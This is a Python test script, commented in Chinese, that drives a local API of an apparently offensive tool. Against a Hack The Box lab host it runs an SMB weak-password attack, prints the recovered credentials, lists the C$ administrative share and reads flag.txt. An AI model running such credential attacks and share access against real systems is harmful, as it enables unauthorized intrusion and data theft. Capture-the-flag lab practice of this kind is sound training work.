#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
测试SMB文件浏览器功能
"""

import requests
import json

# 测试目标（HTB靶机）
HOST = "10.129.101.42"
USERNAME = "admin"
PASSWORD = ""  # 根据实际情况填写

def test_smb_exploit():
    """测试SMB攻击"""
    print("="*60)
    print("测试SMB弱密码攻击")
    print("="*60)
    
    url = "http://localhost:5000/api/smb/exploit"
    
    data = {
        "host": HOST,
        "port": 445,
        "timeout": 10
    }
    
    try:
        response = requests.post(url, json=data, timeout=15)
        result = response.json()
        
        if result.get('success'):
            print(f"✅ 攻击成功!")
            print(f"用户名: {result['credentials']['username']}")
            print(f"密码: {result['credentials']['password']}")
            print(f"共享列表: {result.get('shares', [])}")
            print(f"系统信息: {result.get('os_info', '')}")
            print(f"文件浏览器: {'可用' if result.get('file_browser_available') else '不可用'}")
            return result['credentials']
        else:
            print(f"❌ 攻击失败: {result.get('message', 'Unknown error')}")
            return None
                
    except Exception as e:
        print(f"❌ 请求失败: {e}")
        return None


def test_smb_list(username, password):
    """测试SMB列出文件"""
    print("\n" + "="*60)
    print("测试SMB列出文件")
    print("="*60)
    
    url = "http://localhost:5000/api/smb/list"
    
    data = {
        "host": HOST,
        "username": username,
        "password": password,
        "share": "C$",
        "path": "\\",
        "timeout": 30
    }
    
    try:
        response = requests.post(url, json=data, timeout=35)
        result = response.json()
        
        if result.get('success'):
            print(f"✅ 列出文件成功!")
            print(f"共享: {result['share']}")
            print(f"路径: {result['path']}")
            print(f"文件数量: {len(result.get('files', []))}")
            print("\n文件列表:")
            for f in result.get('files', [])[:10]:
                ftype = f['type']
                fname = f['name']
                fsize = f.get('size', 'N/A')
                print(f"  [{ftype}] {fname} ({fsize} bytes)")
        else:
            print(f"❌ 列出文件失败: {result.get('error', 'Unknown error')}")
                
    except Exception as e:
        print(f"❌ 请求失败: {e}")


def test_smb_read(username, password, filename="flag.txt"):
    """测试SMB读取文件"""
    print("\n" + "="*60)
    print(f"测试SMB读取文件: {filename}")
    print("="*60)
    
    url = "http://localhost:5000/api/smb/read"
    
    data = {
        "host": HOST,
        "username": username,
        "password": password,
        "share": "C$",
        "path": "\\",
        "filename": filename,
        "timeout": 30
    }
    
    try:
        response = requests.post(url, json=data, timeout=35)
        result = response.json()
        
        if result.get('success'):
            print(f"✅ 读取文件成功!")
            print(f"文件名: {result['filename']}")
            print(f"大小: {result['size']} bytes")
            print(f"\n文件内容:\n{result['content']}")
        else:
            print(f"❌ 读取文件失败: {result.get('error', 'Unknown error')}")
                
    except Exception as e:
        print(f"❌ 请求失败: {e}")


if __name__ == "__main__":
    print("\n🔥 SMB文件浏览器测试\n")
    
    # 测试SMB攻击
    creds = test_smb_exploit()
    
    if creds:
        # 测试列出文件
        test_smb_list(creds['username'], creds['password'])
        
        # 测试读取文件
        test_smb_read(creds['username'], creds['password'], "flag.txt")
    
    print("\n✅ 测试完成!")
